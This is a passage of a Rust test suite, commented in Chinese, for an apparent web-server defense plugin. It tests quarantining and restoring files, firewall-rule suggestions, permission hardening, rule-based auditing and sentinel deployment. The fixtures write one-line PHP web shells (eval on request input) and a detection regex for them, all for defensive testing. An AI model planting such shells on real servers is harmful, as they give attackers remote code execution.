    assert_eq!(promote_rows(), 0, "升格台账初始为空");

    // whitelist 确认 → 升格（related 含同指纹攻击议题 + 建议随附）。
    let args = serde_json::json!({
        "action": "issue_feedback",
        "issue_id": defense_id,
        "feedback": "whitelist",
        "note": "防守确认——测试升格",
    });
    let r = call_tool(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let promoted = &v["results"][0]["promoted"];
    assert!(promoted.is_object(), "whitelist 确认必须带升格注记: {}", v);
    assert_eq!(promoted["kind"], "whitelist");
    let related = promoted["related_attack_ids"].as_array().unwrap();
    assert!(
        related
            .iter()
            .any(|x| x.as_str() == Some(attack_id.as_str())),
        "升格关联同指纹攻击议题: {}",
        promoted
    );
    assert!(
        promoted["advice"].as_str().unwrap().contains("disp_repush"),
        "升格随附复现重推建议: {}",
        promoted
    );
    assert_eq!(promote_rows(), 1, "升格台账一行");
    let ledger =
        std::fs::read_to_string(env.data_dir.join("defense").join("promote.jsonl")).unwrap();
    assert!(ledger.contains(&defense_id), "台账含防守议题 id");
    assert!(ledger.contains(&attack_id), "台账含攻击议题 id");

    // false_positive 否认：不升格（台账不涨）。
    std::fs::write(
        www.join("shell1.php"),
        "<?php eval($_REQUEST['tamper-2']); ?>",
    )
    .unwrap();
    let r = call_defense(&st, r#"{"action":"mon_scan"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let r = call_tool(&st, r#"{"action":"issue_list","limit":100}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let defense2 = v["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["face"] == "defense" && x["source"] == "monitor" && x["status"] == "pending")
        .expect("第二枚防守议题");
    let defense2_id = defense2["issue_id"].as_str().unwrap().to_string();
    let args = serde_json::json!({
        "action": "issue_feedback",
        "issue_id": defense2_id,
        "feedback": "false_positive",
        "note": "否认——测试不升格",
    });
    let r = call_tool(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert!(
        v[0].get("promoted").is_none(),
        "false_positive 否认不升格: {}",
        v
    );
    assert_eq!(promote_rows(), 1, "否认不落台账");

    // 幂等同值：重复 whitelist 不再升格（同值幂等短路在升格钩子之前）。
    let args = serde_json::json!({
        "action": "issue_feedback",
        "issue_id": defense_id,
        "feedback": "whitelist",
    });
    let r = call_tool(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["results"][0]["idempotent"], true);
    assert_eq!(promote_rows(), 1, "幂等不重复升格");

    // miss_judged 确认：升格（同路径关联——旧攻击议题 path 命中）。
    std::fs::write(
        www.join("shell1.php"),
        "<?php eval($_REQUEST['tamper-3']); ?>",
    )
    .unwrap();
    let r = call_defense(&st, r#"{"action":"mon_scan"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let r = call_tool(&st, r#"{"action":"issue_list","limit":100}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let defense3 = v["items"]
        .as_array()
        .unwrap()
        .iter()
        .find(|x| x["face"] == "defense" && x["source"] == "monitor" && x["status"] == "pending")
        .expect("第三枚防守议题");
    let defense3_id = defense3["issue_id"].as_str().unwrap().to_string();
    let args = serde_json::json!({
        "action": "issue_feedback",
        "issue_id": defense3_id,
        "feedback": "miss_judged",
        "note": "机械复判确认——测试升格",
    });
    let r = call_tool(&st, &args.to_string());
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let promoted = &v["results"][0]["promoted"];
    assert!(promoted.is_object(), "miss_judged 确认带升格注记: {}", v);
    assert_eq!(promoted["kind"], "miss_judged");
    assert_eq!(promote_rows(), 2, "第二行升格台账");

    // 研判视图升格计数。
    let r = call_defense(&st, r#"{"action":"dj_summary"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["promote_ledger_rows"], 2, "{}", v);
}

// ---------------------------------------------------------------------------
// 防守翼批次四 D（处置四 + 加固四）
// ---------------------------------------------------------------------------

/// 批次 D 分发契约：disp_*/hd_perms 缺 paths 报错 / hd_firewall 防自锁
/// 拒绝（allow_ports 空）/ 空端口列表诚实无对象 / 白名单剥离 + 建议文本 /
/// 非法端口值诚实拒绝 / disp_list 空态 / hd_check 八项核对。
#[test]
fn defense_batch_d_dispatch_contract() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // paths 缺席（disp_suspend/disp_resume/disp_repush/hd_perms 四臂一致）。
    for a in ["disp_suspend", "disp_resume", "disp_repush", "hd_perms"] {
        let r = call_defense(&st, &format!(r#"{{"action":"{a}"}}"#));
        assert!(
            r.is_error && r.content.contains("缺少必填数组参数: paths"),
            "{a} 缺 paths 必须报错: {}",
            r.content
        );
    }

    // disp_list 空态。
    let r = call_defense(&st, r#"{"action":"disp_list"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["ledger_rows"], 0);
    assert_eq!(v["due"], 0);

    // hd_firewall：空端口列表 = 诚实无对象。
    let r = call_defense(
        &st,
        r#"{"action":"hd_firewall","ports":[],"allow_ports":[22]}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["block_ports"].as_array().unwrap().len(), 0);

    // hd_firewall：白名单缺席 = 防自锁拒绝（不给建议）。
    let r = call_defense(&st, r#"{"action":"hd_firewall","ports":[80,443]}"#);
    assert!(
        r.is_error && r.content.contains("防自锁护栏"),
        "allow_ports 空必须防自锁拒绝: {}",
        r.content
    );

    // hd_firewall：白名单剥离 + 三平台建议文本。
    let r = call_defense(
        &st,
        r#"{"action":"hd_firewall","ports":[80,443,8080],"allow_ports":[8080]}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let block = v["block_ports"].as_array().unwrap();
    assert_eq!(block.len(), 2, "白名单端口剥离后封锁 {} ", v);
    assert!(
        block.contains(&serde_json::json!(80)) && block.contains(&serde_json::json!(443)),
        "封锁集 = 80/443: {}",
        v
    );
    let sugg = &v["suggestions"];
    assert!(
        sugg["linux_iptables"]
            .as_str()
            .unwrap()
            .contains("--dport 80")
            && sugg["linux_firewalld"]
                .as_str()
                .unwrap()
                .contains("--remove-port=80/tcp")
            && sugg["windows_netsh"]
                .as_str()
                .unwrap()
                .contains("localport=80"),
        "三平台建议文本: {}",
        sugg
    );
    assert!(
        !sugg["windows_netsh"].as_str().unwrap().contains("8080"),
        "白名单端口不进建议: {}",
        sugg
    );

    // hd_firewall：非法端口值诚实拒绝（不静默丢元素）。
    let r = call_defense(
        &st,
        r#"{"action":"hd_firewall","ports":[80,99999],"allow_ports":[22]}"#,
    );
    assert!(
        r.is_error && r.content.contains("非法端口值"),
        "got: {}",
        r.content
    );

    // hd_check：八项核对（基线缺席态 = baseline/backup/watch/rules/exfil/
    // tap/suspends/estop 全数在场）。
    let r = call_defense(&st, r#"{"action":"hd_check"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let items = v["items"].as_array().unwrap();
    assert_eq!(items.len(), 8, "八项核对: {}", v);
    let names: Vec<&str> = items.iter().filter_map(|i| i["item"].as_str()).collect();
    assert_eq!(
        names,
        vec![
            "baseline", "backup", "watch", "rules", "exfil", "tap", "suspends", "estop",
        ],
        "体检项固定: {:?}",
        names
    );
    let baseline_ok = items.iter().find(|i| i["item"] == "baseline").unwrap()["ok"]
        .as_bool()
        .unwrap();
    assert!(!baseline_ok, "基线缺席 = 体检项诚实假");
}

/// 处置链（批次 D D4）：挂起改名隔离 → 清单持久化 → estop 冻结 sweep →
/// 到期自动恢复 → 仅手动恢复档（ttl 缺席 sweep 不动）→ 手动恢复 → 孤儿
/// 行清账 → 目标不存在/穿越拒绝 → 原路径被占诚实拒不覆盖。
#[test]
fn defense_disp_suspend_resume_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop.clone());
    let www = env.base.join("www");
    let shell1 = www.join("shell1.php");
    let shell1_sus = www.join("shell1.php.gch_suspended");

    // 基线（处置动作顺序闸——先基线后动）。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);

    // 穿越拒绝（safe_rel 闸）。
    let r = call_defense(&st, r#"{"action":"disp_suspend","paths":["../escape"]}"#);
    assert!(r.is_error, "got: {}", r.content);

    // 挂起（ttl=2s 到期自动恢复档）：改名隔离 + 清单持久化。
    let r = call_defense(
        &st,
        r#"{"action":"disp_suspend","paths":["shell1.php","missing.php"],"ttl_secs":2}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["suspended"].as_array().unwrap().len(), 1, "{}", v);
    assert_eq!(
        v["skipped"].as_array().unwrap().len(),
        1,
        "missing 诚实跳过"
    );
    assert!(!shell1.exists(), "原文件必须已改名隔离");
    assert!(shell1_sus.exists(), "挂起位必须在场");
    let disk = std::fs::read_to_string(env.data_dir.join("defense").join("suspends.json")).unwrap();
    let disk: serde_json::Value = serde_json::from_str(&disk).unwrap();
    assert_eq!(disk["rows"].as_array().unwrap().len(), 1, "{}", disk);

    // 清单投影：1 行；到期未至 due=0。
    let r = call_defense(&st, r#"{"action":"disp_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["ledger_rows"], 1);
    assert_eq!(v["due"], 0);

    // estop 冻结 sweep（到期也不动——冻结期诚实跳过）。
    estop.store(true, std::sync::atomic::Ordering::SeqCst);
    std::thread::sleep(std::time::Duration::from_millis(2100));
    let swept = st.engine.disp_sweep();
    assert_eq!(swept["skipped"], "estop", "{}", swept);
    assert!(shell1_sus.exists(), "estop 冻结期挂起位不动");
    estop.store(false, std::sync::atomic::Ordering::SeqCst);

    // 到期后 sweep：自动恢复（清单行摘除 + 文件改回）。
    let r = call_defense(&st, r#"{"action":"disp_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["due"], 1, "到期未恢复 due=1: {}", v);
    let swept = st.engine.disp_sweep();
    assert_eq!(swept["resumed"].as_array().unwrap().len(), 1, "{}", swept);
    assert!(shell1.exists(), "到期自动恢复必须改回原名");
    assert!(!shell1_sus.exists(), "挂起位必须摘除");
    let r = call_defense(&st, r#"{"action":"disp_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["ledger_rows"], 0);

    // 仅手动恢复档（ttl 缺席）：sweep 到期判定不触发（resume_at=0）。
    let r = call_defense(&st, r#"{"action":"disp_suspend","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let swept = st.engine.disp_sweep();
    assert_eq!(
        swept["resumed"].as_array().unwrap().len(),
        0,
        "手动档 sweep 不动: {}",
        swept
    );
    assert!(shell1_sus.exists());

    // 手动恢复。
    let r = call_defense(&st, r#"{"action":"disp_resume","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["resumed"].as_array().unwrap().len(), 1, "{}", v);
    assert!(shell1.exists() && !shell1_sus.exists());

    // 孤儿行清账：挂起位被外部删除 → 恢复诚实对账（清行 + 注记）。
    let r = call_defense(&st, r#"{"action":"disp_suspend","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    std::fs::remove_file(&shell1_sus).unwrap();
    let r = call_defense(&st, r#"{"action":"disp_resume","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let skipped = v["skipped"].as_array().unwrap();
    assert_eq!(skipped.len(), 1);
    assert_eq!(skipped[0]["ledger_orphan_cleared"], true, "{}", v);
    let r = call_defense(&st, r#"{"action":"disp_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["ledger_rows"], 0);

    // 原路径被占：诚实拒不覆盖 + 挂起记录保留。（孤儿案例后原文件缺席——
    // suspend 对缺席文件诚实跳过，先补回原文件再走占用链。）
    std::fs::write(&shell1, "orig-content").unwrap();
    let r = call_defense(&st, r#"{"action":"disp_suspend","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    std::fs::write(&shell1, "OCCUPIED").unwrap();
    let r = call_defense(&st, r#"{"action":"disp_resume","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let skipped = v["skipped"].as_array().unwrap();
    assert!(
        skipped[0]["reason"].as_str().unwrap().contains("已被占用"),
        "{}",
        v
    );
    assert_eq!(
        std::fs::read_to_string(&shell1).unwrap(),
        "OCCUPIED",
        "原文件不许被覆盖"
    );
    let r = call_defense(&st, r#"{"action":"disp_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["ledger_rows"], 1, "挂起记录保留待人工");
    // 清场（测试尾部不留挂起位——Drop 删目录树无碍，此处恢复整洁态）。
    std::fs::remove_file(&shell1).unwrap();
    let r = call_defense(&st, r#"{"action":"disp_resume","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
}

/// 复现重推（批次 D）：委托备份恢复单一路径——篡改后按备份版本写回 +
/// repush 语义标记 + 版本不在册诚实跳过。
#[test]
fn defense_disp_repush_delegates_backup_restore() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let www = env.base.join("www");
    let shell1 = www.join("shell1.php");
    let original = "<?php eval($_POST['c']); ?>";

    // 基线 + 备份。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let r = call_defense(&st, r#"{"action":"bk_take"}"#);
    assert!(!r.is_error, "got: {}", r.content);

    // 篡改后复现重推：字节一致写回 + repush 标记。
    std::fs::write(&shell1, "REPLACED-SHELL").unwrap();
    let r = call_defense(&st, r#"{"action":"disp_repush","paths":["shell1.php"]}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["restored_count"], 1, "{}", v);
    assert_eq!(v["repush"], true, "复现重推语义标记: {}", v);
    assert!(v["note"].as_str().unwrap().contains("复现重推"), "{}", v);
    assert_eq!(std::fs::read_to_string(&shell1).unwrap(), original);

    // 版本不在册：诚实跳过（不静默）。
    let r = call_defense(
        &st,
        r#"{"action":"disp_repush","paths":["shell1.php"],"version":999}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["restored_count"], 0, "{}", v);
    let skipped = v["skipped"].as_array().unwrap();
    assert!(
        skipped[0]["reason"].as_str().unwrap().contains("不在册"),
        "{}",
        v
    );
}

/// 加固链（批次 D D5/item9）：hd_audit 只读审计（规则命中 + 敏感配置
/// 在场，不落改动不立议题）/ hd_perms 默认 dry-run（Windows 形态诚实降
/// 级只读报告）/ hd_check 基线在册后体检项翻转。
#[test]
fn defense_hd_audit_perms_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let www = env.base.join("www");

    // defense 规则面（hd_audit 复用同一规则集）。
    let defense_rules = serde_json::json!({
        "rule_version": 1,
        "suggestions_vocab": ["probe", "track", "ignore"],
        "rules": [
            {"id": "s-eval-request", "layer": "strong",
             "match": {"kind": "content_regex", "value": "eval\\s*\\(\\s*\\$_(POST|GET|REQUEST)"},
             "suggestion": "probe"},
            {"id": "ob-base64", "layer": "obfuscation",
             "match": {"kind": "content_regex", "value": "base64_decode"},
             "suggestion": "track"}
        ]
    });
    std::fs::create_dir_all(env.config_dir.join("rules").join("defense")).unwrap();
    std::fs::write(
        env.config_dir
            .join("rules")
            .join("defense")
            .join("web.json"),
        defense_rules.to_string(),
    )
    .unwrap();

    // 基线 + 敏感密钥文件落位（hd_audit 走树看到）。
    let r = call_defense(&st, r#"{"action":"mon_baseline"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    std::fs::write(www.join("id_rsa"), "FAKE-KEY-MATERIAL").unwrap();

    // 只读审计：规则命中两枚（strong/obfuscation 各一）+ 敏感在场一枚；
    // 审计不立议题、不落改动（id_rsa 内容零接触、议题零新增）。
    let r = call_defense(&st, r#"{"action":"hd_audit"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let findings = v["findings"].as_array().unwrap();
    let find_of = |rel: &str| findings.iter().find(|f| f["rel"] == rel);
    let f1 = find_of("shell1.php").expect("shell1 审计命中");
    assert_eq!(f1["layer"], "strong");
    assert_eq!(f1["rule_id"], "s-eval-request");
    let f2 = find_of("shell2.php").expect("shell2 审计命中");
    assert_eq!(f2["layer"], "obfuscation");
    assert_eq!(f2["rule_id"], "ob-base64");
    let sens = v["sensitive"].as_array().unwrap();
    assert!(
        sens.iter()
            .any(|s| s["rel"] == "id_rsa" && s["kind"] == "敏感配置/密钥文件名"),
        "敏感密钥在场盘点: {}",
        v
    );
    // 只读边界：议题面零新增（审计只报告——不立语料议题）。
    let r = call_defense(&st, r#"{"action":"dj_summary"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 0, "审计不立议题: {}", v);

    // hd_perms：默认 dry-run（未动盘）——Windows 形态诚实降级只读报告；
    // Unix 形态计划行带现/标模式。
    let r = call_defense(
        &st,
        r#"{"action":"hd_perms","paths":["shell1.php","shell2.php"]}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["dry_run"], true, "{}", v);
    assert_eq!(v["applied"].as_array().unwrap().len(), 0, "{}", v);
    let planned = v["planned"].as_array().unwrap();
    assert_eq!(planned.len(), 2, "{}", v);

    // hd_perms 显式执行：Unix 收紧 0o600；Windows 诚实降级（planned 承载）。
    let r = call_defense(
        &st,
        r#"{"action":"hd_perms","paths":["shell1.php"],"dry_run":false}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    #[cfg(unix)]
    {
        use std::os::unix::fs::PermissionsExt as _;
        assert_eq!(v["applied"].as_array().unwrap().len(), 1, "{}", v);
        let mode = std::fs::metadata(www.join("shell1.php"))
            .unwrap()
            .permissions()
            .mode();
        assert_eq!(mode & 0o777, 0o600, "收紧到 0o600");
    }
    #[cfg(not(unix))]
    {
        assert_eq!(v["applied"].as_array().unwrap().len(), 0, "{}", v);
        let planned = v["planned"].as_array().unwrap();
        assert!(
            planned[0]["note"]
                .as_str()
                .unwrap()
                .contains("Windows 形态"),
            "诚实降级注记: {}",
            v
        );
    }

    // hd_check：基线/备份/规则在册后体检项翻转；estop 挂起翻转。
    // 备份在册先行（体检 backup 项 = 备份目录存在版本条目；无备份 = 诚实
    // 报「复现重推无版本可写回」）。
    let r = call_defense(&st, r#"{"action":"bk_take"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let r = call_defense(&st, r#"{"action":"hd_check"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let item_ok = |name: &str| {
        v["items"]
            .as_array()
            .unwrap()
            .iter()
            .find(|i| i["item"] == name)
            .unwrap()["ok"]
            .as_bool()
            .unwrap()
    };
    assert!(item_ok("baseline"), "{}", v);
    assert!(item_ok("backup"), "{}", v);
    assert!(item_ok("rules"), "{}", v);
    assert!(item_ok("suspends"), "清单空 = ok（干净态）: {}", v);
    assert!(item_ok("estop"), "{}", v);
}

/// 批次四 E 现场件全链（asset_push → asset_list → 升级覆盖 → 外来拒不覆盖
/// → 自愈 sweep → asset_remove → 摘行免自愈）：语言感知渲染落盘 + 台账投影
/// + 盘面健康。gd.tmpl 种子手工落 config_dir/language/php/（语言包文件即
///
/// 真相源——无部署臂）；sweep 测试直调（on_start 才拉真线程——线程无关）。
#[test]
fn defense_asset_push_list_remove_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);
    let www = env.base.join("www");

    // 语言包种子（两枚占位符单行字面量位——渲染契约最小合法形态）。
    let lang_dir = env.config_dir.join("language").join("php");
    std::fs::create_dir_all(&lang_dir).unwrap();
    std::fs::write(
        lang_dir.join("gd.tmpl"),
        "<?php // GCSDS sentinel\n$gcrules = '__GCRULES_EMBED__';\n$gcevents = '__GCEVENTS_EMBED__';\n// GCSDE\n",
    )
    .unwrap();

    // lang_list 投影（action 面——语言包是攻防共享消费面）：目录驱动计数
    // + go 缝 reserved 注记恒在场（schema 级静态信息——目录缺席分支同构）。
    let r = call_tool(&st, r#"{"action":"lang_list"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["count"], 1, "{}", v);
    assert_eq!(v["items"][0]["lang"], "php", "{}", v);
    assert!(
        v["reserved"]["go"].as_str().unwrap().contains("预留"),
        "go 缝 reserved 注记: {}",
        v
    );

    // 批次 F 扩展映射实推：jsp 包种子 → asset_push 落 .jsp 扩展（转义臂
    // jsp=Java 双引号字面量——嵌入串按表转义）。python/node 同构不重复实推
    // （常量表单一真相源 + 六包 GD_LANG_EXTS 编译期检查）。
    let jsp_dir = env.config_dir.join("language").join("jsp");
    std::fs::create_dir_all(&jsp_dir).unwrap();
    std::fs::write(
        jsp_dir.join("gd.tmpl"),
        "<% String r = \"__GCRULES_EMBED__\"; String e = \"__GCEVENTS_EMBED__\"; %>\n",
    )
    .unwrap();
    let r = call_defense(
        &st,
        r#"{"action":"asset_push","lang":"jsp","path":"uploads/gouchen_sentinel.jsp"}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["lang"], "jsp", "{}", v);
    assert!(
        v["path"].as_str().unwrap().ends_with(".jsp"),
        "jsp 扩展映射: {}",
        v
    );
    // 卸载 jsp 行（台账回归单行——不污染后续断言）。
    let r = call_defense(
        &st,
        r#"{"action":"asset_remove","paths":["uploads/gouchen_sentinel.jsp"]}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    // go 缝诚实拒（go = 编译形态预留缝——六包扩展映射外，零落盘；哨兵
    // 记录件不适用编译臂，lang_list.reserved 注记声明）。
    let r = call_defense(&st, r#"{"action":"asset_push","lang":"go"}"#);
    assert!(r.is_error, "go 缝必须拒: {}", r.content);
    assert!(r.content.contains("无哨兵扩展映射"), "{}", r.content);
    assert!(r.content.contains("go 缝预留"), "{}", r.content);

    // 下发：显式落点（监控根相对——单一路径安全闸）；新行缺省 record。
    let r = call_defense(
        &st,
        r#"{"action":"asset_push","lang":"php","path":"uploads/gouchen_sentinel.php"}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["action"], "deploy", "{}", v);
    assert_eq!(v["lang"], "php", "{}", v);
    assert_eq!(v["mode"], "record", "新行缺省 record: {}", v);
    let sent_abs = v["path"].as_str().unwrap().to_string();
    let sent_path = www.join("uploads").join("gouchen_sentinel.php");
    assert!(sent_path.is_file(), "哨兵落盘: {}", v);
    let on_disk = std::fs::read_to_string(&sent_path).unwrap();
    assert!(on_disk.contains("mode=record"), "规则嵌入串在文: {on_disk}");
    assert!(
        on_disk.contains(".events.jsonl"),
        "事件档路径嵌入: {on_disk}"
    );
    let events_abs = format!("{sent_abs}.events.jsonl");
    assert_eq!(v["events_path"], events_abs, "{}", v);

    // 台账投影：一行在册、健康在场、规则零条、事件档缺席。
    let r = call_defense(&st, r#"{"action":"asset_list"}"#);
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["total"], 1, "{}", v);
    let row = &v["rows"].as_array().unwrap()[0];
    assert_eq!(row["lang"], "php", "{}", v);
    assert_eq!(row["mode"], "record", "{}", v);
    assert_eq!(row["healthy"], true, "{}", v);
    assert_eq!(row["rules_count"], 0, "{}", v);
    assert_eq!(row["events_exists"], false, "{}", v);
    assert_eq!(row["events_lines"], 0, "{}", v);

    // 升级覆盖：同落点再下发 = upgrade（按台账重渲染；版本递增）。
    let r = call_defense(
        &st,
        r#"{"action":"asset_push","lang":"php","path":"uploads/gouchen_sentinel.php"}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["action"], "upgrade", "{}", v);
    assert!(v["note"].as_str().unwrap().contains("升级覆盖"), "{}", v);

    // 外来文件占位：盘面已有非在册文件 = 诚实拒不覆盖。
    std::fs::write(
        www.join("uploads").join("foreign.php"),
        "<?php // foreign\n",
    )
    .unwrap();
    let r = call_defense(
        &st,
        r#"{"action":"asset_push","lang":"php","path":"uploads/foreign.php"}"#,
    );
    assert!(r.is_error, "外来占位必须拒: {}", r.content);
    assert!(r.content.contains("外来内容不覆盖"), "{}", r.content);
    assert_eq!(
        std::fs::read_to_string(www.join("uploads").join("foreign.php")).unwrap(),
        "<?php // foreign\n",
        "外来文件字节零接触"
    );

    // 自愈 sweep：哨兵文件被清 → 直调 sweep → 按台账重下发（重置重下发语义）。
    std::fs::remove_file(&sent_path).unwrap();
    let swept = st.engine.asset_sweep();
    let healed = swept["healed"].as_array().unwrap();
    assert_eq!(healed.len(), 1, "{}", swept);
    assert_eq!(healed[0]["path"], sent_abs, "{}", swept);
    assert!(sent_path.is_file(), "自愈重下发后哨兵回场");
    // 健康在册（未被清的行不重复 Heal——healthy 供台账面预告）。
    let r = call_defense(&st, r#"{"action":"asset_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["rows"][0]["healthy"], true, "{}", v);

    // 卸载：摘哨兵文件 + 摘台账行；事件档保留（取证面）。
    let r = call_defense(
        &st,
        r#"{"action":"asset_remove","paths":["uploads/gouchen_sentinel.php"]}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    assert_eq!(v["removed"].as_array().unwrap().len(), 1, "{}", v);
    assert_eq!(v["removed"][0]["events_retained"], events_abs, "{}", v);
    assert_eq!(v["ledger_rows"], 0, "{}", v);
    assert!(!sent_path.exists(), "哨兵文件摘除");
    std::fs::write(&events_abs, "{\"ts_ms\":1}\n").unwrap();
    assert!(
        std::path::Path::new(&events_abs).is_file(),
        "事件档保留取证面"
    );

    // 摘行即免自愈：再 sweep 不复活（卸载过的落点不再重生）。
    let swept = st.engine.asset_sweep();
    assert_eq!(swept["healed"].as_array().unwrap().len(), 0, "{}", swept);
    assert!(!sent_path.exists(), "卸载后不复活");
}

/// 批次四 E hook 全链（hook_set 规则表 + 升档 block → D7 重渲染哨兵写回 →
/// 校验拒绝面 → 不在册 skipped 批处理语义 → hook_events 事件档直读）：
/// 嵌入串协议（kind:needle 复合串/两档策略）与事件视图排序。
#[test]
fn defense_hook_set_events_chain() {
    let env = make_env();
    let estop = Arc::new(AtomicBool::new(false));
    let st = plugin_state(&env, Some(fake_llm_success), estop);

    // 语言包种子 + 哨兵下发（hook 面的在册前提）。
    let lang_dir = env.config_dir.join("language").join("php");
    std::fs::create_dir_all(&lang_dir).unwrap();
    std::fs::write(
        lang_dir.join("gd.tmpl"),
        "<?php // GCSDS sentinel\n$gcrules = '__GCRULES_EMBED__';\n$gcevents = '__GCEVENTS_EMBED__';\n// GCSDE\n",
    )
    .unwrap();
    let r = call_defense(
        &st,
        r#"{"action":"asset_push","lang":"php","path":"hooked/gouchen_sentinel.php"}"#,
    );
    assert!(!r.is_error, "got: {}", r.content);
    let sent_abs: String = {
        let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
        v["path"].as_str().unwrap().to_string()
    };
    let events_abs = format!("{sent_abs}.events.jsonl");

    // 版本基线（hook_set 断言相对 +1——不耦合初值）。
    let r = call_defense(&st, r#"{"action":"asset_list"}"#);
    let v: serde_json::Value = serde_json::from_str(&r.content).unwrap();
    let ver_before = v["rows"][0]["rules_version"].as_u64().unwrap();

    // 校验拒绝面（先于一切写盘——四类非法全 loud 拒）。
    for (args, needle) in [
        (
            r#"{"action":"hook_set","paths":["hooked/gouchen_sentinel.php"],"mode":"drop"}"#,
            "mode 非法",
        ),
        (
            r#"{"action":"hook_set","paths":["hooked/gouchen_sentinel.php"],"rules":["nosuchcolon"]}"#,
            "规则形态非法",
        ),
        (
            r#"{"action":"hook_set","paths":["hooked/gouchen_sentinel.php"],"rules":["path:/admin|drop"]}"#,
            "竖线",
        ),
        (
            r#"{"action":"hook_set","paths":["hooked/gouchen_sentinel.php"]}"#,
            "无可更新内容",
        ),
    ] {
        let r = call_defense(&st, args);
        assert!(r.is_error, "必须拒: {args} → {}", r.content);
        assert!(r.content.contains(needle), "{args} → {}", r.content);
    }

    // 正常下发：升档 block + 两条规则 → 重渲染哨兵写回（D7）+ 台账版本 +1。
    let r = call_defense(
        &st,
